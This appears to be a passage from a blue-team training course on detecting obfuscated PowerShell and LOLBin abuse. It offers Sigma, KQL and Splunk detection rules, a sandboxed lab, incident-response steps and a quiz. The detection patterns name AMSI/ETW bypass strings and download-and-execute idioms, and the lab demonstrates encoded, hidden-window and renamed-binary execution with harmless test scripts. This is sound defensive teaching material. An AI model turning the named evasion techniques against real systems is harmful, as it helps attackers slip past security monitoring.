!!! info "Fixes to the original log sample"
    - The original described Sysmon 1's `Hashes` as "a value the attacker changes every time", but this field is **the hash of the program file that ran (`powershell.exe`)**. In LotL it's a legitimate Windows file, so it's **the same every time** — what changes is the command line and script content. (The hash value in the original was also the SHA-256 of the word `test`.)
    - The original's Base64 decoded to `IEX (…).DownloadString(…)`, which didn't match the split-string 4104 text alongside it. The example above uses the actual encoding of the 4104 content.
    - Macros can't be stored in a `.docx`, so it's been changed to `.docm`.

### 5.2. Sigma rule ① — Office app runs a script engine or LOLBin { #sigma-office-child }

```yaml
title: Office Application Spawning a Script Interpreter or LOLBin
id: 8c1d2e3f-4a5b-4c6d-9e7f-0a1b2c3d4e5f
status: experimental
description: |
    Detects Microsoft Office applications starting script interpreters or
    commonly abused Windows binaries. This parent-child chain is rare in normal
    use and stays the same no matter how the script content is rewritten.
references:
    - https://attack.mitre.org/techniques/T1059/001/
    - https://lolbas-project.github.io/
author: BlueTeam SOC Course
date: 2026-12-11
tags:
    - attack.execution
    - attack.t1059.001
    - attack.defense-evasion
    - attack.t1218
    - attack.t1036.003
logsource:
    category: process_creation
    product: windows
detection:
    selection_parent:
        ParentImage|endswith:
            - '\WINWORD.EXE'
            - '\EXCEL.EXE'
            - '\POWERPNT.EXE'
            - '\OUTLOOK.EXE'
            - '\MSACCESS.EXE'
            - '\AcroRd32.exe'
            - '\Acrobat.exe'
    selection_child_image:
        Image|endswith:
            - '\powershell.exe'
            - '\pwsh.exe'
            - '\cmd.exe'
            - '\wscript.exe'
            - '\cscript.exe'
            - '\mshta.exe'
            - '\rundll32.exe'
            - '\regsvr32.exe'
            - '\certutil.exe'
    selection_child_orig:
        OriginalFileName:
            - 'PowerShell.EXE'
            - 'pwsh.dll'
            - 'Cmd.Exe'
            - 'wscript.exe'
            - 'cscript.exe'
            - 'MSHTA.EXE'
            - 'RUNDLL32.EXE'
            - 'REGSVR32.EXE'
            - 'CertUtil.exe'
    condition: selection_parent and 1 of selection_child_*
falsepositives:
    - Business add-ins or macros approved by IT that legitimately launch scripts
level: high
```

The `process_creation` category applies to both Sysmon 1 and Security 4688. Notice that the rule contains **no script content or hashes at all**. That's why it keeps detecting no matter how many times the code changes. PDF readers (`AcroRd32.exe`, `Acrobat.exe`) are document apps too, so they're in the parent list. The child matches on **either** `Image` (file name) **or** `OriginalFileName` (original name), so renamed copies are caught too (section 2.2).

!!! tip "Keep legitimate exceptions narrow with a `filter`"
    Where there's confirmed legitimate business activity — say, an old finance Excel macro running an internal batch file through `cmd.exe` — keep the parent and child conditions as they are and exclude **only that exact command line**. Any other arguments (`-enc`, external URLs) still raise the alert.

    ```yaml
    detection:
        # selection_parent / selection_child_*: same as above
        filter_erp_sync:
            ParentImage|endswith: '\EXCEL.EXE'
            Image|endswith: '\cmd.exe'
            CommandLine|contains: 'netlogon\erp_sync.bat'
        condition: selection_parent and 1 of selection_child_* and not filter_erp_sync
    ```

Browsers (`chrome.exe`, `msedge.exe`) as parents are suspicious too, but legitimate extensions and downloaded installers cause a lot of false positives, so it's better to run them as a **separate rule (medium severity)** rather than in this one.

Web server worker processes (`w3wp.exe`, `httpd.exe`, `tomcat`) as parents are the opposite case: they usually mean a **web shell** and rarely have a legitimate reason, so run them as a separate rule at **high**. The log in [Module 5, section 4.1](module-5.md#log-sample) is exactly a `w3wp.exe → powershell.exe` case.

### 5.3. Sigma rule ② — script queries security product status (4104) { #sigma-4104 }

```yaml
title: PowerShell Script Block Querying Defender Protection Status
id: 2b7e9a41-6c3d-4e8f-a5b2-9d1c0e3f4a6b
status: experimental
description: |
    Detects PowerShell script blocks that query Microsoft Defender protection
    status or preferences, a common discovery step right after initial execution.
    Uses Script Block Logging, so it sees the decoded code even when the
    command line was encoded.
references:
    - https://attack.mitre.org/techniques/T1518/001/
author: BlueTeam SOC Course
date: 2026-12-11
tags:
    - attack.discovery
    - attack.t1518.001
logsource:
    product: windows
    category: ps_script
    definition: 'Requires Script Block Logging (Event ID 4104)'
detection:
    selection:
        ScriptBlockText|contains:
            - 'Get-MpComputerStatus'
            - 'Get-MpPreference'
    condition: selection
falsepositives:
    - IT health-check or compliance scripts that report Defender status
level: medium
```

On its own this rule also catches admin scripts, so it's `medium`. Correlate it: raise the severity when **rule ① fires on the same PC within a few minutes**.

### 5.4. Sigma rule ③ — LOLBin connects directly to a public IP (Sysmon 3) { #sigma-lolbin-network }

```yaml
title: Commonly Abused Windows Binary Connecting Directly to a Public IP
id: 4e6a1c8d-3b2f-4d7e-8a9c-1f0b2e3d4c5a
status: experimental
description: |
    Detects mshta, regsvr32, rundll32 or certutil initiating outbound network
    connections to non-private addresses, a common sign of fetching a second-stage
    payload through a trusted Windows binary.
references:
    - https://attack.mitre.org/techniques/T1218/
author: BlueTeam SOC Course
date: 2026-12-11
tags:
    - attack.defense-evasion
    - attack.t1218.005
    - attack.t1218.010
    - attack.t1218.011
    - attack.command-and-control
    - attack.t1105
logsource:
    category: network_connection
    product: windows
detection:
    selection:
        Initiated: 'true'
        Image|endswith:
            - '\mshta.exe'
            - '\regsvr32.exe'
            - '\rundll32.exe'
            - '\certutil.exe'
    filter_private:
        DestinationIp|cidr:
            - '10.0.0.0/8'
            - '172.16.0.0/12'
            - '192.168.0.0/16'
            - '127.0.0.0/8'
    condition: selection and not filter_private
falsepositives:
    - certutil checking certificate revocation lists (CRL) on public CAs
    - Legitimate components using rundll32 to reach vendor update services
level: medium
```

If you use Defender for Endpoint, the same condition looks like this in KQL:

```kql
DeviceNetworkEvents
| where Timestamp > ago(1d)
| where InitiatingProcessFileName in~ ("mshta.exe", "regsvr32.exe", "rundll32.exe", "certutil.exe")
| where RemoteIPType == "Public"
| project Timestamp, DeviceName, InitiatingProcessFileName, InitiatingProcessCommandLine,
          InitiatingProcessParentFileName, RemoteIP, RemotePort, RemoteUrl
```

### 5.5. Sigma rules ④–⑥ — renamed tools, AMSI/ETW bypass and shells from the web server { #sigma-masquerade-amsi }

#### Rule ④: a Windows tool run under a different name (T1036.003) { #sigma-renamed-binary }

Whatever the parent, raise an alert when **the original name (`OriginalFileName`) doesn't match the file name on disk**.

```yaml
title: Renamed Windows Script Interpreter or LOLBin
id: 6d2f8a14-9b3c-4e71-a5d0-3c8e1f7b2a96
status: experimental
description: |
    Detects well-known Windows binaries whose PE OriginalFileName does not
    match the file name on disk, a sign the binary was copied and renamed to
    slip past name-based rules.
references:
    - https://attack.mitre.org/techniques/T1036/003/
author: BlueTeam SOC Course
date: 2026-12-12
tags:
    - attack.defense-evasion
    - attack.t1036.003
logsource:
    category: process_creation
    product: windows
detection:
    orig_powershell:
        OriginalFileName: 'PowerShell.EXE'
    name_powershell:
        Image|endswith: '\powershell.exe'
    orig_pwsh:
        OriginalFileName: 'pwsh.dll'
    name_pwsh:
        Image|endswith: '\pwsh.exe'
    orig_cmd:
        OriginalFileName: 'Cmd.Exe'
    name_cmd:
        Image|endswith: '\cmd.exe'
    orig_certutil:
        OriginalFileName: 'CertUtil.exe'
    name_certutil:
        Image|endswith: '\certutil.exe'
    orig_mshta:
        OriginalFileName: 'MSHTA.EXE'
    name_mshta:
        Image|endswith: '\mshta.exe'
    orig_rundll32:
        OriginalFileName: 'RUNDLL32.EXE'
    name_rundll32:
        Image|endswith: '\rundll32.exe'
    condition: >
        (orig_powershell and not name_powershell) or
        (orig_pwsh and not name_pwsh) or
        (orig_cmd and not name_cmd) or
        (orig_certutil and not name_certutil) or
        (orig_mshta and not name_mshta) or
        (orig_rundll32 and not name_rundll32)
falsepositives:
    - Software that ships its own renamed copy of one of these tools (rare; confirm, then exclude by exact path)
level: high
```

| Part | Explanation |
|---|---|
| `orig_*` / `name_*` pairs | Pair each tool's "original name" with "the name it should have on disk" |
| `orig_x and not name_x` | Originally x, but not called x now = renamed |
| No parent condition | Catches the renaming itself, whatever the parent (document app, web server…) |

PowerShell 7's original name is `pwsh.dll`, so the two names differ, but because the rule compares pairs (`pwsh.dll` ↔ `\pwsh.exe`), normal use doesn't trigger it. In Defender for Endpoint you can find the same thing like this:

```kql
let Expected = datatable(OrigName:string, DiskName:string) [
    "powershell.exe", "powershell.exe",
    "pwsh.dll",       "pwsh.exe",
    "cmd.exe",        "cmd.exe",
    "certutil.exe",   "certutil.exe",
    "mshta.exe",      "mshta.exe",
    "rundll32.exe",   "rundll32.exe"
];
DeviceProcessEvents
| where Timestamp > ago(7d)
| extend OrigName = tolower(ProcessVersionInfoOriginalFileName)
| join kind=inner Expected on OrigName
| where tolower(FileName) != DiskName
| project Timestamp, DeviceName, AccountName, FileName, FolderPath,
          ProcessVersionInfoOriginalFileName, InitiatingProcessFileName, ProcessCommandLine
```

#### Rule ⑤: AMSI/ETW bypass traces in a script block (4104) { #sigma-amsi-etw }

This looks for the sensor-blinding attempts from section 2.4 in script blocks recorded just before execution.

```yaml
title: AMSI or ETW Tampering Strings in PowerShell Script Block
id: 3f9b6c2e-1a7d-4b85-9e04-7d2a5c8f1b63
status: experimental
description: |
    Detects PowerShell script blocks that reference AMSI or ETW internals
    commonly patched in memory to blind security tools.
references:
    - https://attack.mitre.org/techniques/T1562/001/
author: BlueTeam SOC Course
date: 2026-12-12
tags:
    - attack.defense-evasion
    - attack.t1562.001
logsource:
    product: windows
    category: ps_script
    definition: 'Requires Script Block Logging (Event ID 4104)'
detection:
    selection:
        ScriptBlockText|contains:
            - 'AmsiUtils'
            - 'amsiInitFailed'
            - 'AmsiScanBuffer'
            - 'EtwEventWrite'
    condition: selection
falsepositives:
    - Authorised red team, purple team or detection validation scripts
level: high
```

| String | What it is |
|---|---|
| `AmsiUtils`, `amsiInitFailed` | Names of PowerShell's internal AMSI class and field. They appear in the classic technique of switching AMSI off by changing this value through reflection |
| `AmsiScanBuffer` | The scan function in `amsi.dll`. Appears in techniques that overwrite this function in memory |
| `EtwEventWrite` | The ETW write function in `ntdll.dll`. Appears in techniques that overwrite it to cut the event flow |

!!! warning "4104 records code as written"
    4104 keeps a script block **exactly as it was written before running**. So if the attacker splits a string within the same block, e.g. `'Amsi'+'Utils'`, this rule's strings never appear. Only when the split string is run through `Invoke-Expression` is the joined result recorded again as a new block. That makes this a rule where **"a hit is almost certainly an attack, but no hit doesn't mean you're safe"**. Use it together with EDR tamper detection, the log-gap monitoring in section 2.4, and CLM (section 3.1), which stops this kind of code running at all.

!!! info "What we changed from the revised original's rule"
    The revised original set this rule to `status: production` and `level: critical`. Security checks and red team scripts use the same strings, so we recommend `experimental` and `high`, raising the severity when rule ① fires on the same PC. The tags are also updated to the current format (`attack.defense-evasion`).

#### Rule ⑥: the IIS worker process starting a shell or discovery tool (web shell, NemesIIS) { #sigma-iis-shell }

As in the NemesIIS case in 4.1, this catches the moment the web server process `w3wp.exe` starts a shell or a Windows discovery tool. Whatever flaw the attacker came in through, **what they do once inside** looks much the same, so the rule works for the next IIS vulnerability too.

```yaml
title: IIS Worker Process Spawning a Shell or Discovery Tool
id: 2c7e4b91-5d3a-4f68-8b1e-9a0d6c3f7e25
status: experimental
description: |
    Detects the IIS worker process (w3wp.exe) starting command shells or
    built-in discovery tools, as seen in NemesIIS (CVE-2026-142748)
    exploitation and in web shell activity in general.
references:
    - https://huntress.com/blog/nemesiis-exploitation-iis-aspnet
    - https://attack.mitre.org/techniques/T1505/003/
author: BlueTeam SOC Course
date: 2026-12-12
tags:
    - attack.initial-access
    - attack.t1190
    - attack.persistence
    - attack.t1505.003
logsource:
    category: process_creation
    product: windows
detection:
    selection_parent:
        ParentImage|endswith: '\w3wp.exe'
    selection_child:
        Image|endswith:
            - '\cmd.exe'
            - '\powershell.exe'
            - '\whoami.exe'
            - '\hostname.exe'
            - '\ipconfig.exe'
            - '\tasklist.exe'
            - '\netstat.exe'
            - '\net.exe'
            - '\net1.exe'
            - '\route.exe'
            - '\certutil.exe'
    condition: all of selection_*
falsepositives:
    - Legacy web applications that legitimately shell out (rare; confirm, then exclude by exact CommandLine)
level: high
```

| Part | Explanation |
|---|---|
| `ParentImage`: `w3wp.exe` | IIS's application pool worker process |
| Child list | Shells (`cmd`, `powershell`), discovery tools, and `certutil` for downloading files |
| Why `vbc.exe` and `csc.exe` aren't included | They also appear in normal ASP.NET compilation (the tip in 4.1), so correlate them separately |
| Tags `t1190` · `t1505.003` | Exploiting a public-facing application · web shell |

### 5.6. KQL (Microsoft Defender for Endpoint advanced hunting) { #kql }

**① Office → script engine lineage: how many different command lines?**

```kql
DeviceProcessEvents
| where Timestamp > ago(7d)
| where InitiatingProcessFileName in~ ("winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe")
| where FileName in~ ("powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe",
                      "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe")
     or ProcessVersionInfoOriginalFileName in~ ("powershell.exe", "pwsh.dll", "cmd.exe", "wscript.exe",
                      "cscript.exe", "mshta.exe", "rundll32.exe", "regsvr32.exe", "certutil.exe")
| summarize Events = count(),
            DistinctCommandLines = dcount(ProcessCommandLine),
            Devices = make_set(DeviceName, 20),
            Accounts = make_set(AccountName, 20),
            SampleCommands = make_set(ProcessCommandLine, 5)
            by InitiatingProcessFileName, FileName
| order by Events desc
```

A high `DistinctCommandLines` means **different code ran each time through the same lineage**. Even with polymorphic mutation, this query's grouping (parent and child) stays as one.

**② PowerShell encoded execution with a long Base64 argument**

```kql
DeviceProcessEvents
| where Timestamp > ago(1d)
| where FileName in~ ("powershell.exe", "pwsh.exe")
| where ProcessCommandLine matches regex @"(?i)\s[-/–—―]e[a-z]*\s+[A-Za-z0-9+/=]{40,}"
| project Timestamp, DeviceName, AccountName, InitiatingProcessFileName, ProcessCommandLine
```

The regex catches **abbreviated forms** such as `-e`, `-enc` and `-EncodedCommand`, and only when followed by 40 or more Base64 characters. PowerShell accepts shortened option names, so a rule that only looks for the word `-EncodedCommand` is easy to get around. The option prefix also accepts `/` and look-alike dashes (–, —, ―), not just `-` (section 4.2).

### 5.7. Splunk SPL (Sysmon) { #spl }

```spl
index=windows source="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" EventCode=1
| eval parent=lower(mvindex(split(ParentImage, "\\"), -1)),
       child=lower(mvindex(split(Image, "\\"), -1)),
       orig=lower(coalesce(OriginalFileName, ""))
| where match(parent, "^(winword|excel|powerpnt|outlook|msaccess|acrord32|acrobat)\.exe$")
    AND (match(child, "^(powershell|pwsh|cmd|wscript|cscript|mshta|rundll32|regsvr32|certutil)\.exe$")
         OR match(orig, "^(powershell|pwsh|cmd|wscript|cscript|mshta|rundll32|regsvr32|certutil)\.(exe|dll)$"))
| eval renamed=if(orig!="" AND replace(orig, "\.dll$", ".exe")!=child, "yes", "no")
| eval cmd=lower(CommandLine)
| eval obfuscation_hint=case(
        match(cmd, "\s[-/]e[a-z]*\s+[a-z0-9+/=]{40,}"), "encoded",
        match(cmd, "frombase64string|invoke-expression|\biex\b|downloadstring|net\.webclient"), "decode_or_download",
        match(cmd, "[-/]w(indowstyle)?\s+hidden"), "hidden_window",
        true(), "none")
| stats count, dc(CommandLine) as distinct_cmdlines, values(obfuscation_hint) as hints,
        values(renamed) as renamed, values(orig) as original_names,
        values(host) as hosts, values(User) as users, latest(CommandLine) as last_cmd
        by parent, child
| sort - count
```

`obfuscation_hint` isn't an alert flag — it's a label for **triage priority**. Among the lineage matches, start with the groups tagged `encoded` or `decode_or_download`. Groups with `renamed` set to `yes` are renamed copies, where the original name and file name differ (rule ④).

!!! warning "Field and source names vary by environment"
    Index, source (`XmlWinEventLog:…` or `WinEventLog:…`) and field names depend on which add-on or method you use to collect Sysmon. Check the real names with `| head 5` first, then adjust.

### 5.8. False positive tuning tips { #fp-tuning }

| Cause | Why it trips | How to tune |
|---|---|---|
| **Approved Office add-ins and macros, ERP integration** | e.g. an old finance or logistics Excel macro running `\\corp.local\netlogon\erp_sync.bat` through `cmd.exe` | Keep the parent/child conditions and exclude only the **exact full command line** or **signature** (see the `filter` example in 5.2). Any other arguments (`-enc`, external URLs) still raise a high-severity alert. Pair with a policy allowing only signed macros |
| **IT management and deployment tools** (Intune, SCCM, RMM agents) | Management agents legitimately use `-EncodedCommand` | Exclude on the parent (management agent path) + service account + signature combination |
| **certutil checking revocation lists** | Rule ③ sees `certutil.exe` connecting to a public IP | Legitimate if the destination is a known certificate authority's CRL address and there's no `-urlcache` or `-decode` argument |
| **Health-check scripts querying Defender** | Rule ② fires every day | Exclude narrowly by server, account and script path; keep standalone alerts at low severity |
| **Developer PCs** | Dev tools run cmd and PowerShell often | Baseline the developer group separately, but keep the Office-parent rule without exceptions |

---

## 6. Lab guide (Lab 3): different hashes, same behaviour { #lab-3 }

!!! danger "Safety rules"
    Every script in this lab **does nothing except print a test string**. Run Lab 3-B in a **Windows virtual machine cut off from the internet**, and take a **snapshot** before you start. Don't do it on a work PC or a production server.

### Lab 3-A: check the principles with Python (on any PC) { #lab-3a }

**Goal:** confirm that five scripts doing the same job **all have different hashes**, that decoding the encoding gives you **the original code**, **the limits of entropy**, and that **grouping by lineage shows them as one**. All you need is Python 3.

Save this as `lab3_behaviour_vs_hash.py`.

```python
"""Lab 3-A: same behaviour, different hashes (benign, offline simulation)."""
import base64
import hashlib
import math
import random
from collections import Counter, defaultdict

MESSAGE = "LAB3-TEST: hello from the blue team lab"

# 1. Three scripts that do exactly the same harmless thing
v1 = f'Write-Output "{MESSAGE}"'                                   # plain
v2 = f'$p1 = "LAB3-"; $p2 = "{MESSAGE[5:]}"; Write-Output ($p1 + $p2)'  # renamed + split string
v3_encoded = base64.b64encode(v1.encode("utf-16-le")).decode()      # what -EncodedCommand expects
v3 = f"powershell.exe -NoProfile -EncodedCommand {v3_encoded}"


def mutate(seed):
    """Imitate 'AI rewriting': same behaviour, new variable names every run."""
    rnd = random.Random(seed)
    name = "".join(rnd.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(8))
    return f'${name} = "{MESSAGE}"; Write-Output ${name}'


variants = {"v1 plain": v1, "v2 renamed": v2, "v3 encoded": v3,
            "v4 mutated#1": mutate(1), "v4 mutated#2": mutate(2)}

print("=== Step 1: static view (hashes) ===")
for label, code in variants.items():
    print(f"{label:<13} sha256={hashlib.sha256(code.encode()).hexdigest()[:16]}...")

# 2. What the runtime sees after decoding (like PowerShell Script Block Logging, 4104)
print("\n=== Step 2: decode the encoded layer ===")
decoded = base64.b64decode(v3_encoded).decode("utf-16-le")
print(f"v3 decoded  -> {decoded}")
print(f"same as v1? -> {decoded == v1}")


# 3. Entropy: how 'random-looking' is a command line?
def entropy(s):
    counts = Counter(s)
    return -sum(c / len(s) * math.log2(c / len(s)) for c in counts.values())


print("\n=== Step 3: Shannon entropy of the command line ===")
samples = {
    "admin script": "Get-Service -Name Spooler | Restart-Service -Verbose",
    "plain v1": v1,
    "encoded v3": v3_encoded,
}
for label, s in samples.items():
    print(f"{label:<13} len={len(s):>3}  entropy={entropy(s):.2f} bits/char")

# 4. Behaviour view: simulated process-creation telemetry (Sysmon Event ID 1)
events = [
    {"host": "PC-01", "parent": "explorer.exe", "image": "powershell.exe", "user": "it-admin", "cmd": "Get-Service ..."},
    {"host": "PC-07", "parent": "winword.exe", "image": "powershell.exe", "user": "j.lee", "cmd": v1},
    {"host": "PC-07", "parent": "winword.exe", "image": "powershell.exe", "user": "j.lee", "cmd": v2},
    {"host": "PC-07", "parent": "winword.exe", "image": "powershell.exe", "user": "j.lee", "cmd": v3},
    {"host": "PC-07", "parent": "powershell.exe", "image": "whoami.exe", "user": "j.lee", "cmd": "whoami /groups"},
]
OFFICE = {"winword.exe", "excel.exe", "powerpnt.exe", "outlook.exe"}
SCRIPT = {"powershell.exe", "pwsh.exe", "cmd.exe", "wscript.exe", "cscript.exe", "mshta.exe"}

print("\n=== Step 4: behaviour view (parent -> child lineage) ===")
lineage = defaultdict(list)
for e in events:
    lineage[(e["parent"], e["image"])].append(e)
for (parent, child), evs in lineage.items():
    hashes = {hashlib.sha256(e["cmd"].encode()).hexdigest()[:8] for e in evs}
    flag = "ALERT" if parent in OFFICE and child in SCRIPT else "ok   "
    print(f"[{flag}] {parent:<15} -> {child:<15} events={len(evs)}  distinct command hashes={len(hashes)}")
```

```bash
python3 lab3_behaviour_vs_hash.py
```

**Actual output**

```text
=== Step 1: static view (hashes) ===
v1 plain      sha256=1d10a86b1133d17c...
v2 renamed    sha256=9d00b59154a3e61b...
v3 encoded    sha256=501bb9f1782c5f09...
v4 mutated#1  sha256=aabce38eceaa4924...
v4 mutated#2  sha256=65517e97e6d19f0a...

=== Step 2: decode the encoded layer ===
v3 decoded  -> Write-Output "LAB3-TEST: hello from the blue team lab"
same as v1? -> True

=== Step 3: Shannon entropy of the command line ===
admin script  len= 52  entropy=3.99 bits/char
plain v1      len= 54  entropy=4.39 bits/char
encoded v3    len=144  entropy=3.80 bits/char

=== Step 4: behaviour view (parent -> child lineage) ===
[ok   ] explorer.exe    -> powershell.exe  events=1  distinct command hashes=1
[ALERT] winword.exe     -> powershell.exe  events=3  distinct command hashes=3
[ok   ] powershell.exe  -> whoami.exe      events=1  distinct command hashes=1
```

| Step | What it shows |
|---|---|
| Step 1 | Five scripts doing the same thing **all have different hashes** → a hash blocklist can't stop them in one go |
| Step 2 | Decoding the Base64 gives **exactly v1** → this decoded code is what 4104 sees |
| Step 3 | Encoded v3's entropy (3.80) is **lower than plain** → the limits of entropy-only detection (section 4.2) |
| Step 4 | Three different pieces of code collapse into **one `winword.exe → powershell.exe` group**, caught by a single ALERT |

**Try changing it (homework)**

1. In Step 4, `powershell.exe → whoami.exe` shows as `ok`. Change the code so it also catches **"children of a powershell that raised an ALERT"**. (Hint: in real logs, the chain is linked by process ID or GUID.)
2. Add `mutate(3)` and `mutate(4)` and check that new hashes keep appearing.
3. Add a "Base64 regex" condition to Step 3 (`-e` option + 40 or more Base64 characters) so you pick out encoded commands by **shape** instead of entropy.

### Lab 3-B: confirm it with real logs in a Windows VM { #lab-3b }

**Goal:** see the principles from Lab 3-A in **real Sysmon 1 and PowerShell 4104 logs**.

**What you need**

| Item | Detail |
|---|---|
| Windows 10/11 VM | An evaluation copy is fine. **Network host-only or disconnected**; snapshot before starting |
| Sysmon | `Sysmon64.exe` from Microsoft Sysinternals |
| Sysmon config | SwiftOnSecurity `sysmonconfig-export.xml` (download in advance and copy into the VM) |
| Admin PowerShell | For logging settings and installing Sysmon |

**Step 1: turn on script block logging (admin PowerShell)**

```powershell
$key = "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
New-Item -Path $key -Force | Out-Null
Set-ItemProperty -Path $key -Name EnableScriptBlockLogging -Value 1
```

**Step 2: install Sysmon**

```powershell
.\Sysmon64.exe -accepteula -i .\sysmonconfig-export.xml
```

**Step 3: run three scripts that do the same thing (normal PowerShell or cmd)**

```powershell
Set-Content -Path .\v1.ps1 -Value 'Write-Output "LAB3-TEST: hello from the blue team lab"'
Set-Content -Path .\v2.ps1 -Value '$p1 = "LAB3-"; $p2 = "TEST: hello from the blue team lab"; Write-Output ($p1 + $p2)'
Get-FileHash .\v1.ps1, .\v2.ps1 | Format-Table Hash, Path

powershell.exe -NoProfile -ExecutionPolicy Bypass -File .\v1.ps1
powershell.exe -NoProfile -ExecutionPolicy Bypass -File .\v2.ps1
cmd.exe /c powershell.exe -NoProfile -EncodedCommand VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAiAEwAQQBCADMALQBUAEUAUwBUADoAIABoAGUAbABsAG8AIABmAHIAbwBtACAAdABoAGUAIABiAGwAdQBlACAAdABlAGEAbQAgAGwAYQBiACIA
```

All three should print the same `LAB3-TEST: hello from the blue team lab`. The Base64 on the last line is the same value as `v3_encoded` in Lab 3-A.

**Step 3-2: build and run double obfuscation (splitting + encoding) with PowerShell itself**

This time, build code that splits even the command name, have PowerShell encode it to Base64, and run it in a hidden window.

```powershell
$code = '$x = "LAB3-"; $y = "TEST: double obfuscation"; &("Write-" + "Output") ($x + $y)'
Set-Content -Path .\v4.ps1 -Value $code
Get-FileHash .\v1.ps1, .\v4.ps1 | Format-Table Hash, Path

$encoded = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($code))
cmd.exe /c "powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand $encoded"
```

The window is hidden, so it's normal to see nothing on screen. Even so, in Steps 4 and 5 you'll find `-WindowStyle Hidden -EncodedCommand` in Sysmon 1, and in 4104 **the split pieces and how they're combined**, such as `&("Write-" + "Output")`.

**Step 3-3: run a renamed PowerShell (masquerading, T1036.003)**

```powershell
Copy-Item "$env:WINDIR\System32\WindowsPowerShell\v1.0\powershell.exe" .\svchost_update.exe
.\svchost_update.exe -NoProfile -Command "Write-Output 'LAB3-TEST: renamed binary'"
Get-FileHash "$env:WINDIR\System32\WindowsPowerShell\v1.0\powershell.exe", .\svchost_update.exe | Format-Table Hash, Path
```

You should see `LAB3-TEST: renamed binary` on screen. Only the name has changed — it's the same program — so both files show the same hash. Your security product may raise a warning on this run; if it does, that means masquerading detection is working.

**Step 4: check lineage in Sysmon 1**

```powershell
Get-WinEvent -LogName 'Microsoft-Windows-Sysmon/Operational' -FilterXPath '*[System[EventID=1]]' -MaxEvents 50 |
  ForEach-Object {
    $d = @{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }
    [pscustomobject]@{ Time = $_.TimeCreated; Parent = $d.ParentImage; Image = $d.Image
                       OriginalFileName = $d.OriginalFileName; CommandLine = $d.CommandLine }
  } |
  Where-Object { $_.Image -like '*powershell.exe' -or $_.OriginalFileName -eq 'PowerShell.EXE' } | Format-List
```

**Step 5: check the decoded code in 4104**

```powershell
Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -FilterXPath '*[System[EventID=4104]]' -MaxEvents 100 |
  ForEach-Object {
    $d = @{}; ([xml]$_.ToXml()).Event.EventData.Data | ForEach-Object { $d[$_.Name] = $_.'#text' }
    [pscustomobject]@{ Time = $_.TimeCreated; ScriptBlock = $d.ScriptBlockText }
  } |
  Where-Object ScriptBlock -like '*LAB3*' | Format-List
```

For a quick look at just the last five minutes, you can filter by time instead:

```powershell
Get-WinEvent -FilterHashtable @{
    LogName   = 'Microsoft-Windows-PowerShell/Operational'
    Id        = 4104
    StartTime = (Get-Date).AddMinutes(-5)
} | Select-Object TimeCreated, Message | Format-List
```

**What to check (results may vary slightly by environment)**

| Observation | What you should see |
|---|---|
| `Get-FileHash` | `v1.ps1` and `v2.ps1` have different hashes |
| Sysmon 1, third run | `ParentImage` is `cmd.exe`, and `CommandLine` is unreadable Base64 |
| 4104 | Even for the third run, the **decoded code** `Write-Output "LAB3-TEST: …"` is visible |
| 4104 for v2 | The code split across variables shows as written → different surface strings, but the same `Write-Output` in the end |
| Step 3-2 | Nothing appears on screen, but Sysmon 1 shows `-WindowStyle Hidden` and 4104 keeps the split pieces |
| Step 3-3 | In Sysmon 1, `Image` is `…\svchost_update.exe` but `OriginalFileName` is `PowerShell.EXE`. Both files have the same `Get-FileHash` value |

!!! tip "Going further"
    Convert Sigma rule ① from section 5.2 with `sigma-cli` into a Splunk query or similar, then try a version with `cmd.exe` as the parent instead of `WINWORD.EXE` and see how it matches these lab logs.

**Step 6: clean up**

Revert to the snapshot, or remove Sysmon with `Sysmon64.exe -u` and delete the registry key, `v1.ps1`, `v2.ps1`, `v4.ps1` and `svchost_update.exe`.

---

## 7. First response for a host with suspected fileless or polymorphic activity { #response }

In a fileless attack, **the evidence lives in memory**. So "just reboot it" or "run a full scan and reimage" can destroy the most important evidence.

| Step | Action | In practice | Why |
|---|---|---|---|
| 1 | **Network isolation (leave the power on)** | Use the EDR's host isolation, or the host firewall to block everything except the management channel | Cuts internal spread and external control (C2) while preserving memory evidence |
| 2 | **Capture volatile evidence** | Most volatile first: ① memory dump ② running processes, parent links and command lines ③ network connections (`netstat -ano` to match connections to process IDs) ④ logon sessions ⑤ scheduled tasks and services. Use EDR live response or memory acquisition tools (WinPmem, Magnet RAM Capture, etc.) | Evidence that vanishes on reboot comes first (RFC 3227's "order of volatility") |
| 3 | **Preserve logs** | Check the Sysmon, 4104 and 4688 events already in the SIEM, and copy the PC's event log files (.evtx) | Before the attacker clears them |
| 4 | **Check persistence** | Run registry keys, Startup folder, scheduled tasks, new services (System log 7045), WMI event subscriptions (Sysmon 19–21), changed logging or Defender settings | Remove anything that brings it back after a reboot |
| 5 | **Check scope** | Hunt for the same parent–child lineage, command-line pattern, attachment name or external IP on other PCs (KQL ① in section 5.6, and 5.4) | It may not be just one machine |
| 5-2 | **Check sensor integrity** | Is the Sysmon service running, is the script block logging registry value still 1, is the EDR agent reporting normally, and are AMSI and Defender settings unchanged? | Restore with broken sensors and you won't see the next attack either |
| 6 | **Restore from a trusted image** | Reinstall from the standard image, reset credentials (accounts that signed in on that PC), monitor closely | "Rebuilt" is more certain than "cleaned" |

!!! abstract "Sections 5–7 key takeaway"
    Tie **lineage (Sysmon 1, 4688) + decoded code (4104) + memory access (Sysmon 8, 10) + outbound connections (Sysmon 3)** together by PC, time and process. If something's suspicious: **isolate without powering off → capture memory first → remove persistence → check scope → rebuild**.

---

## 8. Wrap-up: scenario quiz { #quiz }

**Q1. In one day, 300 PowerShell scripts, every one with a different hash, ran across several PCs. None are on the hash blocklist. What's the most effective detection approach?**

- A) Add all 300 hashes to the blocklist and be done.
- B) Detect on behaviour that doesn't change when the code mutates, such as parent–child lineage (e.g. `WINWORD.EXE → powershell.exe`) and the decoded code in 4104.
- C) Block the hash of the PowerShell executable (`powershell.exe`).
- D) Update antivirus definitions twice a day.

